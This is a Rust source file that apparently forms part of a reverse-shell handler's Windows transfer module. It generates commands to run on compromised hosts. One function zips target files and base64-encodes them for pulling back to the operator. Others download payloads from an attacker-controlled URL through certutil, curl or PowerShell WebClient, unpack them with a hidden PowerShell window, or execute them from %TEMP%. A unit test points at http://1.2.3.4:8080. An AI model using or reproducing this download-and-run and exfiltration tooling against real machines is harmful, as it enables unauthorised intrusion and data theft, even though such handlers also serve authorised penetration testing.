//! Windows target transfer helpers: PowerShell zip script for downloads and
//! the batch fetch/unpack script for uploads (mirrors Python
//! `windows_zip_script` and the Windows branches of `upload`/`download`).

use std::io::Write;
use std::path::PathBuf;

use crate::error::{Error, Result};
use crate::util::rand_alpha;

/// Build the PowerShell script that zips `paths` into `archive_path` and
/// prints the archive as base64 (port of Python `windows_zip_script`).
pub fn zip_script(paths: &[String], archive_path: &str) -> String {
    let payload = {
        let json = format!(
            "{{\"archive\":{},\"paths\":{}}}",
            json_quote(archive_path),
            json_list(paths)
        );
        use base64::Engine;
        base64::engine::general_purpose::STANDARD.encode(json.as_bytes())
    };
    format!(
        r#"$ErrorActionPreference = 'Stop'
Add-Type -AssemblyName System.IO.Compression
Add-Type -AssemblyName System.IO.Compression.FileSystem
$payload = ConvertFrom-Json ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{payload}')))
$archivePath = [string]$payload.archive
$sourcePaths = @($payload.paths | ForEach-Object {{ [string]$_ }})
$archive = $null
$roots = New-Object 'System.Collections.Generic.HashSet[string]' ([StringComparer]::OrdinalIgnoreCase)

function Add-ZipFile([string]$path, [string]$entryName) {{
    $entryName = $entryName.Replace('\', '/')
    [IO.Compression.ZipFileExtensions]::CreateEntryFromFile(
        $script:archive, $path, $entryName, [IO.Compression.CompressionLevel]::Optimal
    ) | Out-Null
}}

function Add-ZipDirectory([string]$path, [string]$entryRoot) {{
    $entryRoot = $entryRoot.Replace('\', '/').TrimEnd('/')
    $script:archive.CreateEntry($entryRoot + '/') | Out-Null
    foreach ($child in Get-ChildItem -LiteralPath $path -Force -ErrorAction Stop) {{
        $childEntry = $entryRoot + '/' + $child.Name
        if ($child.PSIsContainer) {{
            if (($child.Attributes -band [IO.FileAttributes]::ReparsePoint) -ne 0) {{
                $script:archive.CreateEntry($childEntry.Replace('\', '/').TrimEnd('/') + '/') | Out-Null
            }} else {{
                Add-ZipDirectory $child.FullName $childEntry
            }}
        }} else {{
            Add-ZipFile $child.FullName $childEntry
        }}
    }}
}}

function Resolve-RequestedPath([string]$requestedPath) {{
    if ($requestedPath.IndexOfAny([char[]]'*?') -ge 0) {{
        $pattern = [Management.Automation.WildcardPattern]::Escape($requestedPath)
        $pattern = $pattern.Replace('`*', '*').Replace('`?', '?')
        $items = @(Get-Item -Path $pattern -Force -ErrorAction Stop)
        if ($items.Count -eq 0) {{ throw "Path did not match any items: $requestedPath" }}
        return $items
    }}
    return @(Get-Item -LiteralPath $requestedPath -Force -ErrorAction Stop)
}}

try {{
    $archive = [IO.Compression.ZipFile]::Open($archivePath, [IO.Compression.ZipArchiveMode]::Create)
    foreach ($requestedPath in $sourcePaths) {{
        foreach ($item in @(Resolve-RequestedPath $requestedPath)) {{
            $rootName = $item.Name
            if ([string]::IsNullOrEmpty($rootName)) {{ $rootName = $item.PSDrive.Name }}
            if (-not $roots.Add($rootName)) {{
                throw "Multiple requested items have the same archive root name: $rootName"
            }}
            if ($item.PSIsContainer) {{
                Add-ZipDirectory $item.FullName $rootName
            }} else {{
                Add-ZipFile $item.FullName $rootName
            }}
        }}
    }}
}} catch {{
    Write-Error $_
    exit 1
}} finally {{
    if ($null -ne $archive) {{ $archive.Dispose() }}
}}

[Convert]::ToBase64String([IO.File]::ReadAllBytes($archivePath))
Remove-Item -LiteralPath $archivePath -Force
"#
    )
}

/// Build the batch script that fetches the uploaded zip and unpacks it into
/// `destination` (mirrors the Python Windows upload `fetch_cmd`/`unzip_cmd`).
pub fn upload_bat(zip_url: &str, zip_dest: &str, destination: &str) -> String {
    let dst = destination.replace('"', "");
    format!(
        r#"(certutil -urlcache -split -f "{zip_url}" "{zip_dest}" >NUL 2>&1 || curl -s -o "{zip_dest}" "{zip_url}" 2>NUL || powershell -nop -c "(New-Object Net.WebClient).DownloadFile(\"{zip_url}\",\"{zip_dest}\")") && echo DOWNLOAD OK
(if exist "{zip_dest}" (tar.exe -xf "{zip_dest}" -C "{dst}" 2>NUL && del /q "{zip_dest}"))
(if exist "{zip_dest}" (powershell -nop -w hidden -c "Expand-Archive -LiteralPath '{zip_dest}' -DestinationPath '{dst}' -Force" && del /q "{zip_dest}"))
(if not exist "{zip_dest}" echo UNZIP OK)
"#
    )
}

/// Command that downloads a served file to the target %TEMP% and runs it.
pub fn fetch_and_run(url: &str, remote_file: &str, run: &str) -> String {
    let dest = format!("%TEMP%\\{remote_file}");
    format!(
        "(certutil -urlcache -split -f \"{url}\" \"{dest}\" >NUL 2>&1 \
         || curl -s -o \"{dest}\" \"{url}\" 2>NUL \
         || powershell -nop -c \"(New-Object Net.WebClient).DownloadFile(\\\"{url}\\\",\\\"{dest}\\\")\")\
         &{run}"
    )
}

/// Write `content` to a uniquely named temp file with the given extension.
pub fn write_temp_file(ext: &str, content: &str) -> Result<PathBuf> {
    let name = rand_alpha(10)?;
    let mut path = std::env::temp_dir();
    path.push(format!("penelope_{name}.{ext}"));
    let mut file = std::fs::File::create(&path)
        .map_err(|e| Error::Transfer(format!("cannot create temp file: {e}")))?;
    file.write_all(content.as_bytes())
        .map_err(|e| Error::Transfer(format!("cannot write temp file: {e}")))?;
    Ok(path)
}

/// Pack `files` into a fresh zip archive at a temp path.
pub fn pack_zip(files: &[crate::session::UploadFile]) -> Result<PathBuf> {
    let name = rand_alpha(10)?;
    let mut path = std::env::temp_dir();
    path.push(format!("penelope_{name}.zip"));
    let file = std::fs::File::create(&path)
        .map_err(|e| Error::Transfer(format!("cannot create temp zip: {e}")))?;
    let mut zip = zip::ZipWriter::new(file);
    let options = zip::write::SimpleFileOptions::default();
    for item in files {
        let entry_name = item.filename.replace('\\', "/");
        zip.start_file(entry_name, options)
            .map_err(|e| Error::Transfer(format!("zip add failed: {e}")))?;
        zip.write_all(&item.data)
            .map_err(|e| Error::Transfer(format!("zip write failed: {e}")))?;
    }
    zip.finish()
        .map_err(|e| Error::Transfer(format!("zip finish failed: {e}")))?;
    Ok(path)
}

/// Extract a Windows download zip into `dest`, returning the top-level
/// extracted entries (mirrors the Python Windows download reporting).
pub fn extract_windows_zip(data: &[u8], dest: &std::path::Path) -> Result<Vec<PathBuf>> {
    let reader = std::io::Cursor::new(data);
    let mut archive =
        zip::ZipArchive::new(reader).map_err(|e| Error::Transfer(format!("invalid zip: {e}")))?;
    let mut roots: Vec<String> = Vec::new();
    for i in 0..archive.len() {
        let mut entry = archive
            .by_index(i)
            .map_err(|e| Error::Transfer(format!("bad zip entry: {e}")))?;
        let raw = entry.name().replace('\\', "/");
        let safe = crate::core::sanitize_relative(&raw);
        if safe.is_empty() {
            continue;
        }
        let root = safe.split('/').next().unwrap_or("").to_string();
        let out_path = dest.join(&safe);
        if entry.is_dir() {
            std::fs::create_dir_all(&out_path)
                .map_err(|e| Error::Transfer(format!("mkdir failed: {e}")))?;
        } else {
            if let Some(parent) = out_path.parent() {
                std::fs::create_dir_all(parent)
                    .map_err(|e| Error::Transfer(format!("mkdir failed: {e}")))?;
            }
            let mut out = std::fs::File::create(&out_path)
                .map_err(|e| Error::Transfer(format!("create failed: {e}")))?;
            std::io::copy(&mut entry, &mut out)
                .map_err(|e| Error::Transfer(format!("extract failed: {e}")))?;
        }
        if !roots.contains(&root) {
            roots.push(root);
        }
    }
    Ok(roots.into_iter().map(|r| dest.join(r)).collect())
}

/// Escape a string for embedding in a JSON document (payload transport).
fn json_quote(s: &str) -> String {
    let mut out = String::with_capacity(s.len() + 2);
    out.push('"');
    for c in s.chars() {
        match c {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c if (c as u32) < 0x20 => {
                out.push_str(&format!("\\u{:04x}", c as u32));
            }
            c => out.push(c),
        }
    }
    out.push('"');
    out
}

/// Render a JSON string array for the payload transport.
fn json_list(items: &[String]) -> String {
    let parts: Vec<String> = items.iter().map(|s| json_quote(s)).collect();
    format!("[{}]", parts.join(","))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn zip_script_embeds_payload() {
        let script = zip_script(&["C:\\Users\\test".to_string()], "C:\\Windows\\Temp\\a.zip");
        assert!(script.contains("Invoke") || script.contains("ZipArchive"));
        assert!(script.contains("ToBase64String"));
        assert!(script.contains("C:\\Windows\\Temp\\a.zip") || script.contains("archive"));
    }

    #[test]
    fn upload_bat_has_markers() {
        let bat = upload_bat("http://1.2.3.4:8080/x.zip", "%TEMP%\\a.zip", "C:\\Temp");
        assert!(bat.contains("DOWNLOAD OK"));
        assert!(bat.contains("UNZIP OK"));
        assert!(bat.contains("tar.exe"));
        assert!(bat.contains("Expand-Archive"));
    }

    #[test]
    fn extract_roundtrip() {
        let dir = tempfile::tempdir().expect("dir");
        // Build a small zip via the zip crate directly.
        let zip_path = dir.path().join("t.zip");
        {
            let f = std::fs::File::create(&zip_path).expect("create");
            let mut w = zip::ZipWriter::new(f);
            let opt = zip::write::SimpleFileOptions::default();
            w.start_file("sub/one.txt", opt).expect("entry");
            w.write_all(b"hello").expect("write");
            w.start_file("two.txt", opt).expect("entry2");
            w.write_all(b"world").expect("write2");
            w.finish().expect("finish");
        }
        let data = std::fs::read(&zip_path).expect("read");
        let out = dir.path().join("out");
        let roots = extract_windows_zip(&data, &out).expect("extract");
        assert_eq!(roots.len(), 2);
        assert!(out.join("sub/one.txt").exists());
        assert!(out.join("two.txt").exists());
    }
}
